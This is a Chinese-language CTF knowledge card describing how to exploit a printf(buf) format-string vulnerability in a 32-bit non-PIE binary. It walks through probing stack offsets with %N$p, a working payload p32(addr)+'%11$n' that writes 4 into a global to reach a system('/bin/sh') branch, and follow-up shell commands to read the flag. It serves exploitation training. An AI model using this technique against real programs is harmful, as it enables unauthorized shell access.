---
id: printf-buf-fmtstr-n-write-global-flag-branch
name: printf(buf) 无格式参数：%n 写全局变量触发 system 分支（32 位无 PIE）
description: read 长度等于缓冲区大小、canary 存在导致无法溢出时，改走 printf(buf) 直接格式化字符串漏洞：用 %N$n 把 4 写进全局变量命中 x==4 分支拿 shell
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# printf(buf) 无格式参数：%n 写全局变量触发 system 分支（32 位无 PIE）

## 触发信号

- 反汇编里出现 `read(0, buf, N)` 后紧跟 `printf(buf)`，**没有第二个参数**（`mov [esp], eax; call printf` 只压了一个实参）→ 直接格式化字符串漏洞，用户输入就是格式串。
- 同时 `read` 的长度 N **恰好等于**缓冲区大小（如 `sub esp,0x50` + `read(0, esp+0x2c, 0x50)`），且二进制导入了 `__stack_chk_fail`（canary 存在）→ **栈溢出路线被彻底堵死**，别再去算 padding / 找 ret gadget。
- 之后有 `printf("%d!\n", x)` 与 `if (x == 4) { puts("running sh..."); system("/bin/sh"); }`，`x` 是 `.data` 里的全局变量（`objdump -s -j .data` 能看到初值，如 `03000000` = 3）。
- 团队按「ret2win / 栈溢出」推进，反复调偏移都失败，并把失败归因为「canary 猜不到」。

## 步骤

1. **先判定「溢出不可行」再换攻击面**：`read` 长度 == 缓冲区大小 ⇒ 一个字节都溢不出；canary 存在 ⇒ 即使能溢出也要先泄漏。两条都成立时，唯一剩下的写原语就是 `%n`。
2. **确认 `%n` 没被过滤**：直接发 `%11$n` 之类，若程序不崩且后续输出正常，说明 `%n` 可用（很多题会 `prctl` 或过滤，先验证）。
3. **定位缓冲区在格式串参数里的位置**（这是本卡最关键的实测步骤，别靠猜）：
   - 先发 `%1$p|%2$p|...|%10$p` 看前 10 个参数（通常是栈上残留、read 长度、libc 地址）。
   - 再发 `AAAABBBB.%11$p.%12$p.%13$p`：若回显 `AAAABBBB.0x41414141.0x42424242`，则**缓冲区起点 = 第 11 个参数**。
   - 注意 `read` 上限会截断回显：一次探测别超过 N 字节，分 8 个一组发。
4. **算「指针放在 payload 开头」时的参数序号**：payload 前 4 字节是指针，它占掉第 11 个参数；`%11$n` 里的 `11` 就是它。若把指针放在 payload 末尾，序号要按 `11 + 偏移/4` 重算 —— 放开头最省心。
5. **构造最小 payload**：`p32(目标全局变量地址) + b'%11$n'`。
   - `%n` 写入的值 = **到目前为止 printf 已输出的字符数**。指针本身被 `%11$n` 当作 `%n` 的「已输出字符」吗？不会 —— 但指针的 4 个字节会先被 printf 原样输出（因为它们是格式串的字面字节），所以已输出字符数 = 4。
   - 因此 `p32(addr) + b'%11$n'` 恰好把 **4** 写进 `addr`，正好命中 `x == 4`。这是「用指针字节数当写入值」的技巧，不需要 `%4c` 之类的填充。
   ```python
   import struct
   p32 = lambda x: struct.pack('<I', x)
   payload = p32(0x804a02c) + b'%11$n'      # 9 字节
   assert len(payload) == 9 and payload[4:] == b'%11$n'
   print(payload.hex())                      # 2ca00408253131246e
   ```
6. **投递时把命令接在后面**：`system("/bin/sh")` 起的是非交互 shell，一次投递 `payload + b'\n' + b'id; ls -la; cat /flag*\n'`，省一次往返。
7. **回显判据**：先看到 `running sh...` 再看到命令输出 ⇒ 分支命中。若只看到 `3!` 说明 `x` 没被写（参数序号错或 `%n` 被过滤）。

## 证据

- 反汇编：`main` 里 `sub esp,0x50` / `lea eax,[esp+0x2c]` / `read(0, eax, 0x50)` / `mov [esp], eax` / `call printf` —— 只有一个实参，格式串即用户输入。
- `.data` dump：`0x804a02c` 处 `03000000` ⇒ 初值 3；远程发 `AAAA` 回显 `AAAA` + `3!`，确认远程也是 3。
- 参数定位实测：`AAAABBBB.%11$p.%12$p` → `0x41414141`、`0x42424242` ⇒ 缓冲区起点是第 11 个参数。
- 利用实测：`2ca00408253131246e`（= `p32(0x804a02c) + b'%11$n'`）投递后程序打印 `running sh...` 并给出 uid=1000 的 shell，`cat /flag` 拿到 flag。
- 反证：`read` 长度 0x50 == 缓冲区 0x50，且 `__stack_chk_fail` 被导入 ⇒ 栈溢出路线不可能成功。

## 坑

- **别在「read 长度 == 缓冲区大小」时继续调溢出偏移**：一个字节都溢不出，调偏移是纯浪费。先量 `read` 的第三个参数与 `sub esp` 的关系。
- **`%n` 的写入值 = 已输出字符数，不是「你想写的数」**：把目标地址放在 payload 开头，它的 4 个字节会被 printf 原样输出，正好凑出 4。想写别的值（如 0x11）就要在指针前加 `%13c` 之类填充，或改用 `%hhn` 分字节写。
- **参数序号必须实测**：`%11$p` 里的 11 依赖「缓冲区在栈上的位置」，不同编译/不同 `sub esp` 值会变。用 `AAAABBBB` 做标记实测，别照抄。
- **探测回显会被 `read` 上限截断**：一次发 20 个 `%N$p` 会超过 0x50 字节，回显被砍掉一半，看起来像「参数不存在」。分 8 个一组发。
- **`%n` 写的是 4 字节**：目标若是 `int`（4 字节）正好；若是 `char`/`short` 要用 `%hhn`/`%hn`，否则会踩坏相邻变量。
- **拿到 shell 后别只发 `cat flag`**：flag 常在 `/flag`、`/flag.txt`（可能是符号链接），用 `cat /flag* flag* 2>/dev/null` 一次覆盖多种路径。
